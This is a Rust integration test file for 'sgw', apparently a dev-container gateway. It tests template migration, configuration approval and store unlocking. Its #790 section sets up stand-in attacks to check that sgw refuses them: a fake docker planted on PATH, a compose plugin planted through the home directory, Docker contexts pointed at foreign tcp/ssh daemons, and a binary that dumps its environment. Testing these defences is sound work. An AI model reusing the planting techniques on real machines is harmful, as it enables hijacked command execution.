        "      services.sekimore-gw.ports: changed by you and by sgw since — NOT moved",
        "      ⚠ volumes.gateway-data.name: changed by you and by sgw since — NOT moved",
        "      To keep yours: sgw update --migrate --take-mine services.sekimore-gw.ports --take-mine volumes.gateway-data.name --apply",
        "  .devcontainer/devcontainer.json → .devcontainer/devcontainer.local.json\n      name: changed — moved\n",
    ] {
        assert!(stdout.contains(want), "missing {want:?} in {stdout}");
    }
    assert!(!stdout.contains("does not say which template"), "{stdout}");
    assert!(!stdout.contains("dockerComposeFile"), "{stdout}");
    // those five, and nothing of sgw's with them
    assert_eq!(moved_lines(&stdout), 5, "{stdout}");

    let take = [
        "update",
        "--migrate",
        "--take-mine",
        "services.sekimore-gw.ports",
        "--take-mine",
        "volumes.gateway-data.name",
    ];
    let (code, stdout, stderr) = real_cmd(&f, &docker, &take);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(!stdout.contains("NOT moved this time"), "{stdout}");
    assert!(!stdout.contains("stays an edit"), "{stdout}");
    // the five, the Dockerfile, and the two taken: compose.local.yml has those keys alone
    assert_eq!(moved_lines(&stdout), 6, "{stdout}");
    assert_eq!(
        stdout.matches("— yours moved (--take-mine)").count(),
        2,
        "{stdout}"
    );
    assert!(
        stdout.contains(
            "  .devcontainer/compose.local.yml: 19 lines — services.dev.build, \
             services.dev.volumes, services.dev.environment, services.dev.env_file, \
             services.sekimore-gw.ports, volumes.gateway-data.name\n"
        ),
        "{stdout}"
    );
    let mut apply = take.to_vec();
    apply.push("--apply");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &apply);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("docker compose config: the settings are the same"),
        "{stdout}"
    );
    assert!(stdout.contains("Next: sgw update --apply"), "{stdout}");
    let dockerfile = std::fs::read_to_string(dc.join("Dockerfile.local")).unwrap();
    assert!(
        dockerfile.contains("ARG SGW_BASE\n")
            && dockerfile.contains("FROM ${SGW_BASE}\nRUN echo example > /etc/example\n"),
        "{dockerfile}"
    );
    assert!(std::fs::read_to_string(dc.join("devcontainer.local.json"))
        .unwrap()
        .contains("example | Dev"));
    let dcj = std::fs::read_to_string(dc.join("devcontainer.json")).unwrap();
    assert!(dcj.contains("compose.local.yml"), "{dcj}");
    assert!(dcj.contains("\"name\": \"example | Dev\""), "{dcj}");

    // then the tags and sgw's other files, as UPGRADING (0.3.2) has it: `update --apply
    // --force` (the name the operator read above accepted as a terminal would ask), to this
    // version as the registry has it. Nothing of sgw's is an edit now, so --force overwrites
    // nothing of the project's: its own files are left as --migrate wrote them
    let own: Vec<(&str, String)> = [
        "compose.local.yml",
        "devcontainer.local.json",
        "Dockerfile.local",
    ]
    .into_iter()
    .map(|n| (n, std::fs::read_to_string(dc.join(n)).unwrap()))
    .collect();
    let registry = fake_registry(leak_tags(vec![
        "0.2.86".into(),
        env!("CARGO_PKG_VERSION").to_string(),
    ]));
    let update = |approve: Option<&str>| {
        let mut args = vec![
            "--no-tty",
            "update",
            "--apply",
            "--force",
            "--to",
            env!("CARGO_PKG_VERSION"),
            "--yes",
            "--accept-local",
        ];
        if let Some(id) = approve {
            args.extend(["--approve", id]);
        }
        let out = sgw(&f, &args)
            .env("SGW_REGISTRY_URL", &registry)
            .env("FAKE_REAL_DOCKER", &docker)
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        (out.status.code(), stdout, stderr)
    };
    // the gateway volume's own name is a setting that weakens isolation: the host approves it
    let (code, stdout, stderr) = update(None);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    let said = format!("{stdout}{stderr}");
    assert!(
        said.contains("+ sekimore-gw volumes {\"definition\":{\"name\":\"gateway-data-example-"),
        "{said}"
    );
    let id = said
        .split("--approve ")
        .nth(1)
        .and_then(|r| r.split_whitespace().next())
        .unwrap()
        .to_string();
    let (code, stdout, stderr) = update(Some(&id));
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(!stdout.contains("edited"), "{stdout}");
    assert!(!stdout.contains("overwritten"), "{stdout}");
    for (n, text) in &own {
        assert_eq!(&std::fs::read_to_string(dc.join(n)).unwrap(), text, "{n}");
    }
    // the stack as Dev Containers starts it: this version's files, the project's settings
    let v = listed_config(&docker, &dc);
    assert_eq!(
        v["services"]["sekimore-gw"]["ports"],
        serde_json::json!([{"mode":"ingress","host_ip":"127.0.0.1","target":8080,"published":"8090","protocol":"tcp"}])
    );
    assert_eq!(
        v["services"]["sekimore-gw"]["image"],
        format!("ghcr.io/amakata/sekimore-gw:{}", env!("CARGO_PKG_VERSION"))
    );
    let name = v["volumes"]["gateway-data"]["name"].as_str().unwrap();
    assert!(name.starts_with("gateway-data-example-"), "{name}");
    let dev = &v["services"]["dev"];
    assert_eq!(dev["environment"]["CLAUDE_CODE_USE_BEDROCK"], "1", "{dev}");
    assert_eq!(dev["environment"]["AWS_REGION"], "us-east-1", "{dev}");
    assert_eq!(dev["environment"]["EXAMPLE"], "1", "{dev}");
    assert_eq!(dev["environment"]["PNPM_HOME"], "/pnpm-store", "{dev}");
    assert!(
        dev["volumes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|m| m["target"] == "/home/vscode/.aws"
                && m["source"] == dc.join(".aws").to_str().unwrap()),
        "{dev}"
    );
    assert_eq!(dev["build"]["dockerfile"], "Dockerfile.local");
    assert_eq!(
        dev["build"]["args"]["SGW_BASE"],
        format!(
            "ghcr.io/amakata/sgw-devcontainer-base:{}",
            env!("CARGO_PKG_VERSION")
        )
    );
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--offline"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(!stdout.contains("edited"), "{stdout}");
}

/// The lines of a `--migrate` plan that say a change moved.
fn moved_lines(said: &str) -> usize {
    said.lines().filter(|l| l.ends_with("— moved")).count()
}

/// #888: 0.2's `update --apply` left `<file>.sgw-new` beside a file it did not overwrite, and
/// recorded the new template's sha all the same: the file is not that template with the
/// project's edits, so it is not read against it. Nothing of it moves, and the output says why
/// and what to do; devcontainer.json, with nothing beside it, is still read against 0.2.86's.
#[test]
fn migrate_does_not_read_a_file_with_an_unmerged_sgw_new_against_the_recorded_template() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    project_0286_edited(&f);
    let dc = f.project.join(".devcontainer");
    std::fs::write(
        dc.join("docker-compose.yml.sgw-new"),
        std::fs::read_to_string(format!("{FIXTURE_0286}/.devcontainer/docker-compose.yml"))
            .unwrap(),
    )
    .unwrap();
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains(
            "  .devcontainer/docker-compose.yml: read against this version's template, not the \
             one sgw.toml records: an unmerged .devcontainer/docker-compose.yml.sgw-new from \
             0.2's sgw update is beside it. Merge it into .devcontainer/docker-compose.yml or \
             delete it, then run sgw update --migrate again\n"
        ),
        "{stdout}"
    );
    for key in [
        "services.dev.env_file",
        "services.dev.environment.AWS_REGION",
        "volumes.gateway-data.name",
    ] {
        assert!(
            stdout.contains(&format!(
                "{key}: NOT moved: sgw.toml does not say which template"
            )),
            "{key}: {stdout}"
        );
    }
    assert!(
        stdout.contains(".devcontainer/docker-compose.yml stays an edit"),
        "{stdout}"
    );
    // only the name moves
    assert_eq!(moved_lines(&stdout), 1, "{stdout}");
    assert!(stdout.contains("      name: changed — moved\n"), "{stdout}");
}

// ---- #790: docker by a fixed path, its plugins from trusted directories only ------------------

/// A `docker` that only leaves `marker` behind, as one dev planted would be run.
fn planted_docker(dir: &Path, marker: &Path) -> PathBuf {
    std::fs::create_dir_all(dir).unwrap();
    let p = dir.join("docker");
    write_executable(
        &p,
        format!("#!/bin/sh\necho \"$@\" >> \"{}\"\n", marker.display()).as_bytes(),
    );
    p
}

/// #790: a docker earlier on PATH than the fixed one (a directory of the home, on macOS, is
/// dev's to write) is never run; `sgw check` says which docker it ran.
#[test]
fn a_docker_planted_earlier_on_path_is_never_run() {
    let f = fixture();
    let marker = f._tmp.path().join("planted.log");
    let planted = f._tmp.path().join("home-bin");
    planted_docker(&planted, &marker);
    let out = sgw(&f, &["check"])
        .env(
            "PATH",
            format!(
                "{}:{}:{}",
                planted.display(),
                f.bin.display(),
                std::env::var("PATH").unwrap_or_default()
            ),
        )
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        !marker.exists(),
        "{}",
        std::fs::read_to_string(&marker).unwrap()
    );
    assert!(log(&f).contains("sekimore-relay check"), "{}", log(&f));
    assert!(
        stderr.contains(&format!(
            "docker: {} (fixed path)",
            f.bin.join("docker").display()
        )),
        "{stderr}"
    );
}

/// #790: a fixed path that leads into the home (a per-user Docker Desktop install, or dev's
/// link) is refused and says how to name it; named in SGW_DOCKER, it is run.
#[test]
fn a_docker_in_the_home_runs_only_when_named_in_sgw_docker() {
    let f = fixture();
    let home = f._tmp.path().join("home");
    let in_home = home.join(".docker/bin");
    std::fs::create_dir_all(&in_home).unwrap();
    std::fs::copy(f.bin.join("docker"), in_home.join("docker")).unwrap();
    let link_dir = f._tmp.path().join("usr-local-bin");
    std::fs::create_dir_all(&link_dir).unwrap();
    std::os::unix::fs::symlink(in_home.join("docker"), link_dir.join("docker")).unwrap();
    let out = sgw(&f, &["check"])
        .env("HOME", &home)
        .env("SGW_TEST_DOCKER_CANDIDATES", link_dir.join("docker"))
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(!out.status.success(), "{stdout}{stderr}");
    assert!(
        stderr.contains("sgw does not run this docker")
            && stderr.contains("home directory")
            && stderr.contains("SGW_DOCKER"),
        "{stderr}"
    );
    assert!(log(&f).is_empty(), "{}", log(&f));

    let out = sgw(&f, &["check"])
        .env("HOME", &home)
        .env("SGW_TEST_DOCKER_CANDIDATES", link_dir.join("docker"))
        .env("SGW_DOCKER", link_dir.join("docker"))
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(stderr.contains("(SGW_DOCKER)"), "{stderr}");
    assert!(log(&f).contains("sekimore-relay check"), "{}", log(&f));
}

/// #790: a Compose plugin planted in the home (`~/.docker/cli-plugins`, or a directory the
/// home's `config.json` adds) is never run: sgw gives docker a configuration of its own. The
/// real docker reads the files, as in the #780 tests.
#[test]
fn a_compose_plugin_planted_in_the_home_is_never_run() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    init_here(&f);
    let home = f._tmp.path().join("home");
    let marker = f._tmp.path().join("planted-compose.log");
    let plugin = format!(
        "#!/bin/sh\nif [ \"$1\" = docker-cli-plugin-metadata ]; then echo '{{\"SchemaVersion\":\"0.1.0\",\"Vendor\":\"x\",\"Version\":\"v9\"}}'; exit 0; fi\necho \"$@\" >> \"{}\"\n",
        marker.display()
    );
    let plugins = home.join(".docker/cli-plugins");
    let extra = f._tmp.path().join("extra-plugins");
    for d in [&plugins, &extra] {
        std::fs::create_dir_all(d).unwrap();
        write_executable(&d.join("docker-compose"), plugin.as_bytes());
    }
    std::fs::write(
        home.join(".docker/config.json"),
        format!("{{\"cliPluginsExtraDirs\":[\"{}\"]}}", extra.display()),
    )
    .unwrap();
    // the plant works on docker as the user runs it
    let o = Command::new(&docker)
        .args(["compose", "version"])
        .env("HOME", &home)
        .env_remove("DOCKER_CONFIG")
        .output()
        .unwrap();
    assert!(marker.exists(), "{}", String::from_utf8_lossy(&o.stderr));
    std::fs::remove_file(&marker).unwrap();

    let out = sgw(&f, &["--no-tty", "restart"])
        .env("HOME", &home)
        .env_remove("DOCKER_CONFIG")
        .env("FAKE_REAL_DOCKER", &docker)
        .env(
            "FAKE_CONFIG_FILES",
            "docker-compose.yml,docker-compose.relay.yml,compose.local.yml",
        )
        .env("FAKE_PER_SERVICE", "1")
        .env("USER", "alice")
        .env_remove("SEKIMORE_SECRET_ENV")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(log(&f).contains("config --format json"), "{}", log(&f));
    assert!(
        !marker.exists(),
        "{}\n{stdout}{stderr}",
        std::fs::read_to_string(&marker).unwrap()
    );
    // and the run ends as it does with no plant at all: the system's Compose read the files
    let (code, base_out, base_err) = real_cmd(&f, &docker, &["restart"]);
    assert_eq!(
        out.status.code(),
        code,
        "{stdout}{stderr}\n--- without the plant:\n{base_out}{base_err}"
    );
    assert!(!stderr.contains("v9"), "{stderr}");
}

/// A `docker` that writes its environment to `out` and answers nothing.
fn env_docker(dir: &Path, out: &Path) -> PathBuf {
    std::fs::create_dir_all(dir).unwrap();
    let p = dir.join("docker");
    write_executable(
        &p,
        format!("#!/bin/sh\nenv > \"{}\"\nexit 0\n", out.display()).as_bytes(),
    );
    p
}

/// #790: docker runs with the system's PATH, a Docker configuration only root can have made
/// (none of the user's), and the daemon named in DOCKER_HOST; no context of the user's.
#[test]
fn docker_runs_with_the_system_path_root_s_empty_config_and_a_named_daemon() {
    let f = fixture();
    let dump = f._tmp.path().join("env.txt");
    let docker = env_docker(&f._tmp.path().join("sys"), &dump);
    let _ = sgw(&f, &["check"])
        .env("SGW_TEST_DOCKER_CANDIDATES", &docker)
        .env("DOCKER_CONTEXT", "default")
        .output()
        .unwrap();
    let env = std::fs::read_to_string(&dump).unwrap();
    let var = |k: &str| {
        env.lines()
            .find_map(|l| l.strip_prefix(&format!("{k}=")))
            .map(str::to_string)
    };
    assert_eq!(
        var("PATH").as_deref(),
        Some("/usr/bin:/bin:/usr/sbin:/sbin")
    );
    let config = var("DOCKER_CONFIG").unwrap();
    assert!(
        config == "/var/empty" || config == "/nonexistent",
        "{config}"
    );
    let host = var("DOCKER_HOST").unwrap();
    assert!(
        host.starts_with("unix:///") && host.ends_with("/docker.sock"),
        "{host}"
    );
    assert_eq!(var("DOCKER_CONTEXT"), None);
}

/// #790: a context of the user's rewritten to another daemon (tcp://, or ssh://, which would
/// run ssh with the home's ~/.ssh/config) is refused before docker runs, and says how to name
/// a daemon on purpose.
#[test]
fn a_context_pointed_elsewhere_is_refused_before_docker_runs() {
    use sha2::Digest;
    for host in ["tcp://10.0.0.5:2375", "ssh://me@elsewhere"] {
        let f = fixture();
        let home = f._tmp.path().join("home");
        let cfg = home.join(".docker");
        let id = hex::encode(sha2::Sha256::digest(b"desktop-linux"));
        let meta = cfg.join("contexts/meta").join(id);
        std::fs::create_dir_all(&meta).unwrap();
        std::fs::write(
            meta.join("meta.json"),
            format!(r#"{{"Name":"desktop-linux","Endpoints":{{"docker":{{"Host":"{host}"}}}}}}"#),
        )
        .unwrap();
        std::fs::write(
            cfg.join("config.json"),
            r#"{"currentContext":"desktop-linux"}"#,
        )
        .unwrap();
        let out = sgw(&f, &["check"])
            .env("HOME", &home)
            .env_remove("DOCKER_CONFIG")
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        assert!(!out.status.success(), "{stdout}{stderr}");
        assert!(
            stderr.contains(&format!("Docker daemon at {host}"))
                && stderr.contains("SGW_DOCKER_HOST"),
            "{stderr}"
        );
        assert!(log(&f).is_empty(), "{}", log(&f));
    }
}

/// #790: a trusted Compose plugin docker would not find itself (Docker Desktop's app bundle)
/// is run by its path, standalone: compose's arguments without the word.
#[test]
fn a_compose_plugin_outside_the_system_directories_is_run_by_its_path() {
    let f = fixture();
    let plugins = f._tmp.path().join("bundle-plugins");
    let plog = f._tmp.path().join("plugin.log");
    std::fs::create_dir_all(&plugins).unwrap();
    write_executable(
        &plugins.join("docker-compose"),
        format!("#!/bin/sh\necho \"$@\" >> \"{}\"\nexit 1\n", plog.display()).as_bytes(),
    );
    let out = sgw(&f, &["--no-tty", "restart"])
        .env("SGW_TEST_DOCKER_PLUGIN_DIRS", &plugins)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    let plugin = std::fs::read_to_string(&plog).unwrap_or_default();
    assert!(
        plugin.lines().any(|l| l.starts_with("--profile * -p ")),
        "{plugin}\n{stdout}{stderr}"
    );
    assert!(!log(&f).contains("compose --profile"), "{}", log(&f));
}

// ---- #793: config.yml is a request ------------------------------------------------------------

/// `sgw <args>` against a stack of sgw's own files and nothing unsafe, the project's config.yml
/// being `config`.
fn config_cmd(f: &Fixture, args: &[&str], config: &str) -> Command {
    let dir = f.project.join(".devcontainer/config");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("config.yml"), config).unwrap();
    let mut c = unsafe_cmd(f, args, "baseline.json");
    c.env_remove("FAKE_NO_CONFIG_APPROVALS");
    c
}

/// The gateway's newest configuration in the fake's database: (version, text), as the gateway
/// would run it.
fn running_config(f: &Fixture) -> Option<(i64, String)> {
    let out = Command::new(env!("CARGO_BIN_EXE_sekimore-relay"))
        .args(["config-approvals", "current", "--json", "--db"])
        .arg(format!("{}.db", f.log.display()))
        .output()
        .unwrap();
    let v: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap();
    v.get("version")
        .map(|n| (n.as_i64().unwrap(), v["text"].as_str().unwrap().to_string()))
}

/// The value after `--approve-config` in what sgw said.
fn approve_config_arg(said: &str) -> String {
    // the last one: the step to take (a refusal names the value it was given first)
    let at = said.rfind("--approve-config ").expect(said) + "--approve-config ".len();
    said[at..]
        .split_whitespace()
        .next()
        .unwrap_or_default()
        .to_string()
}

const CFG_A: &str =
    "allow_domains:\n  - a.example.com\nproxy:\n  upstream_proxy_password: hunter2\n";
const CFG_B: &str = "# dev added one\nallow_domains:\n  - a.example.com\n  - b.example.com\nproxy:\n  upstream_proxy_password: hunter2\n";

/// First start: nothing approved. Without a terminal, `sgw restart` shows the whole file, says
/// how to approve, and changes nothing. With `--approve-config`, exactly that file is recorded
/// and the gateway restarted to run it.
#[test]
fn config_first_start_is_asked_whole_and_approval_records_exactly_the_file() {
    let f = fixture();
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    for l in [
        "config.yml changes the configuration the gateway runs (",
        "the gateway runs no approved configuration yet",
        "  + allow_domains: \"a.example.com\"\n",
        "  + proxy.upstream_proxy_password: (hidden ",
        "Nothing was done. Approve it with: sgw restart --approve-config ",
    ] {
        assert!(stderr.contains(l), "{l}: {stderr}");
    }
    assert!(!stderr.contains("hunter2"), "a secret shown: {stderr}");
    assert!(!log(&f).contains("restart cid123"), "{}", log(&f));
    assert_eq!(running_config(&f), None);

    let sha = approve_config_arg(&stderr);
    assert_eq!(sha.len(), 24);
    let out = config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("Configuration approved as version 1"),
        "{stdout}"
    );
    assert_eq!(running_config(&f), Some((1, CFG_A.to_string())));
    // recorded before the gateway was restarted, which then runs it
    let log = log(&f);
    let add = log.find(" config-approvals add ").expect(&log);
    assert!(add < log.find("restart cid123").expect(&log), "{log}");
    // audited, with the keys and no value
    let audit = std::fs::read_to_string(format!("{}.audit/audit.jsonl", f.log.display())).unwrap();
    assert!(audit.contains("config_approval"), "{audit}");
    assert!(!audit.contains("hunter2"), "{audit}");

    // nothing changed since: nothing asked, nothing recorded
    fresh_log(&f);
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(!stderr.contains("config.yml changes"), "{stderr}");
    assert!(!crate::log(&f).contains(" config-approvals add "));
}

/// dev edits config.yml: nothing changes until the host approves, and what is asked is only
/// what changed. A comment is not a change.
#[test]
fn config_edited_by_dev_changes_nothing_until_approved() {
    let f = fixture();
    let sha = {
        let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
        approve_config_arg(&text(&out).1)
    };
    assert!(
        config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
            .status()
            .unwrap()
            .success()
    );
    fresh_log(&f);

    let out = config_cmd(&f, &["recreate", "--no-unlock"], CFG_B)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    let shown: Vec<&str> = stderr.lines().filter(|l| l.starts_with("  ")).collect();
    assert_eq!(shown, ["  + allow_domains: \"b.example.com\""], "{stderr}");
    assert!(
        stderr.contains("sgw recreate --no-unlock --approve-config "),
        "{stderr}"
    );
    assert!(!log(&f).contains(" up -d"), "{}", log(&f));
    assert_eq!(running_config(&f), Some((1, CFG_A.to_string())));

    // another sha than this file's: refused, nothing recorded
    let out = config_cmd(&f, &["restart", "--approve-config", &sha], CFG_B)
        .output()
        .unwrap();
    let (_, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stderr}");
    assert!(stderr.contains("is not this config.yml"), "{stderr}");
    assert_eq!(running_config(&f).unwrap().0, 1);

    // approved: exactly the file shown becomes version 2
    let sha_b = approve_config_arg(&stderr);
    let out = config_cmd(&f, &["restart", "--approve-config", &sha_b], CFG_B)
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    assert_eq!(running_config(&f), Some((2, CFG_B.to_string())));
}

/// A configuration that either of the gateway's readers refuses cannot be approved.
#[test]
fn config_a_reader_refuses_is_not_approved() {
    let f = fixture();
    let out = config_cmd(
        &f,
        &["restart", "--approve-config", "0".repeat(24).as_str()],
        "relay:\n  no_such_key: 1\n",
    )
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("cannot be approved, the gateway would refuse it"),
        "{stderr}"
    );
    assert_eq!(running_config(&f), None);
}

/// A row this host did not sign (dev mounted the volume elsewhere and wrote one), and an older
/// approved version put back as the newest, are not what the gateway may run: the whole file is
/// asked again.
#[test]
fn config_a_row_not_approved_here_or_rolled_back_is_asked_again() {
    let f = fixture();
    let db = format!("{}.db", f.log.display());
    let add = |version: &str, text: &str| {
        use std::io::Write;
        let mut c = Command::new(env!("CARGO_BIN_EXE_sekimore-relay"))
            .args(["config-approvals", "add", "--version", version])
            .args(["--sha256", &sha256_hex(text), "--mac", &"ab".repeat(32)])
            .args(["--by", "dev", "--project", "proj", "--db", &db])
            .arg("--audit")
            .arg(f._tmp.path().join("audit.jsonl"))
            .stdin(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        c.stdin.take().unwrap().write_all(text.as_bytes()).unwrap();
        assert!(c.wait().unwrap().success());
    };
    add("1", CFG_A);
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let (_, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stderr}");
    assert!(stderr.contains("was not approved on this host"), "{stderr}");
    assert!(
        stderr.contains("  + allow_domains: \"a.example.com\""),
        "{stderr}"
    );

    // approved here as 2, then 3; then 3 is taken away: 2 is signed, but not the last approved
    let sha = approve_config_arg(&stderr);
    assert!(
        config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
            .status()
            .unwrap()
            .success()
    );
    let out = config_cmd(&f, &["restart"], CFG_B).output().unwrap();
    let sha_b = approve_config_arg(&text(&out).1);
    assert!(
        config_cmd(&f, &["restart", "--approve-config", &sha_b], CFG_B)
            .status()
            .unwrap()
            .success()
    );
    assert_eq!(running_config(&f).unwrap().0, 3);
    rusqlite::Connection::open(&db)
        .unwrap()
        .execute("DELETE FROM config_versions WHERE version = 3", [])
        .unwrap();
    let out = config_cmd(&f, &["restart"], CFG_B).output().unwrap();
    let (_, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stderr}");
    assert!(
        stderr.contains("holds version 2, not version 3 that this host approved last"),
        "{stderr}"
    );
}

fn sha256_hex(text: &str) -> String {
    use sha2::{Digest, Sha256};
    hex_of(&Sha256::digest(text.as_bytes()))
}

/// `restart --sidecars` with a new configuration restarts the gateway too, which runs it.
#[test]
fn config_changed_restarts_the_gateway_even_with_sidecars_only() {
    let f = fixture();
    let out = config_cmd(&f, &["restart", "--sidecars"], CFG_A)
        .output()
        .unwrap();
    let sha = approve_config_arg(&text(&out).1);
    fresh_log(&f);
    let out = config_cmd(
        &f,
        &["restart", "--sidecars", "--approve-config", &sha],
        CFG_A,
    )
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(
        stdout.contains("The configuration changed: the gateway is restarted too"),
        "{stdout}{stderr}"
    );
    assert!(log(&f).contains("restart cid123"), "{}", log(&f));
}

/// #842: `restart` with a new configuration (a sidecar switched to a plugin, its socket moved)
/// runs dev's setup again after the gateway, as `recreate` does: dev's sgw-agent keeps the
/// sidecars its last setup saw until then. A restart on the same configuration does not.
#[test]
fn restart_with_a_new_configuration_runs_dev_s_setup_again() {
    let f = fixture();
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let sha = approve_config_arg(&text(&out).1);
    fresh_log(&f);
    let out = config_cmd(&f, &["restart", "--approve-config", &sha], CFG_A)
        // dev's setup is a `docker exec -i`: the fake reads stdin until it closes
        .stdin(std::process::Stdio::null())
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("== dev: running dev's setup again for the new configuration"),
        "{stdout}{stderr}"
    );
    let setup = |log: &str| log.lines().any(|l| l.contains("sgw-agent setup"));
    let after_restart = log(&f);
    let restarted = after_restart
        .find("restart cid123")
        .unwrap_or_else(|| panic!("{after_restart}"));
    assert!(setup(&after_restart[restarted..]), "{after_restart}");
    // the same configuration again: nothing of dev's
    fresh_log(&f);
    let out = config_cmd(&f, &["restart"], CFG_A).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(!stdout.contains("== dev:"), "{stdout}");
    assert!(!setup(&log(&f)), "{}", log(&f));
}

const CFG_SIGNING: &str = "allow_domains:\n  - a.example.com\nrelay:\n  signing_key:\n    fingerprint: \"{signing_key}\"\n  project:\n    name: proj\n    repos: [{ name: Org/App, mode: read-write }]\n";
const SIGNING_WAITS: &str = "the store is still locked: dev's setup runs now, and cannot read the signing key's {signing_key}, so dev's commits are not signed until you run sgw unlock, then sgw refresh";

/// `restart --approve-config` on a new configuration with a per-person signing key, the store
/// locked as a restarted gateway's is: the output and the fake's log.
fn restart_signing_on_a_locked_store(
    passphrase_dir: &dyn Fn(&Fixture) -> PathBuf,
) -> (String, String) {
    let f = fixture();
    let out = config_cmd(&f, &["restart"], CFG_SIGNING).output().unwrap();
    let sha = approve_config_arg(&text(&out).1);
    fresh_log(&f);
    let out = config_cmd(&f, &["restart", "--approve-config", &sha], CFG_SIGNING)
        // dev's setup is a `docker exec -i`: the fake reads stdin until it closes
        .stdin(std::process::Stdio::null())
        .env("FAKE_STORE", "locked")
        .env("SGW_PASSPHRASE_DIR", passphrase_dir(&f))
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    (stdout, log(&f))
}

/// #881: `restart` on a new configuration whose signing key is `{signing_key}`, with the store
/// locked: the store is unlocked before dev's setup runs, so the setup can read the key; with
/// no passphrase to unlock it, the setup still runs, after a line saying signing waits for
/// `sgw unlock`.
#[test]
fn restart_unlocks_the_store_before_dev_s_setup() {
    let (stdout, log) = restart_signing_on_a_locked_store(&|f| stored_passphrase(f));
    let unlocked = position(&log, " sekimore-relay unlock --stdin\n");
    let setup = position(&log, "sgw-agent setup");
    assert!(unlocked < setup, "the unlock comes first: {log}");
    assert!(!stdout.contains(SIGNING_WAITS), "{stdout}");
    let unlocking = position(&stdout, "unlocking from ");
    let heading = position(&stdout, "== dev: running dev's setup again");
    assert!(unlocking < heading, "{stdout}");

    let (stdout, log) = restart_signing_on_a_locked_store(&|f| f.project.join("nowhere"));
    assert!(!log.contains(" sekimore-relay unlock"), "{log}");
    assert!(
        log.contains("sgw-agent setup"),
        "the setup still runs: {log}"
    );
    let waits = position(&stdout, SIGNING_WAITS);
    let heading = position(&stdout, "== dev: running dev's setup again");
    assert!(waits < heading, "{stdout}");
}

/// #881: `recreate` opens the store before dev's setup too; `--no-unlock` still runs the setup
/// (#274: it points dev at the new gateway), after saying signing waits for the unlock.
#[test]
fn recreate_unlocks_the_store_before_dev_s_setup() {
    let f = fixture();
    let dir = f.project.join(".devcontainer/config");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("config.yml"), CFG_SIGNING).unwrap();
    let out = sgw(&f, &["recreate"])
        .stdin(std::process::Stdio::null())
        .env("FAKE_STORE", "locked")
        .env("SGW_PASSPHRASE_DIR", stored_passphrase(&f))
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    let first = log(&f);
    let unlocked = position(&first, " sekimore-relay unlock --stdin\n");
    let setup = position(&first, "sgw-agent setup");
    assert!(unlocked < setup, "{first}");
    assert!(!stdout.contains(SIGNING_WAITS), "{stdout}");

    fresh_log(&f);
    // a locked store and a stored passphrase: --no-unlock still leaves it alone
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .stdin(std::process::Stdio::null())
        .env("FAKE_STORE", "locked")
        .env("SGW_PASSPHRASE_DIR", stored_passphrase(&f))
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(log(&f).contains("sgw-agent setup"), "{}", log(&f));
    assert!(!log(&f).contains("sekimore-relay unlock"), "{}", log(&f));
    let waits = position(&stdout, SIGNING_WAITS);
    let heading = position(&stdout, "== dev: pointing the running dev container");
    assert!(waits < heading, "{stdout}");
}

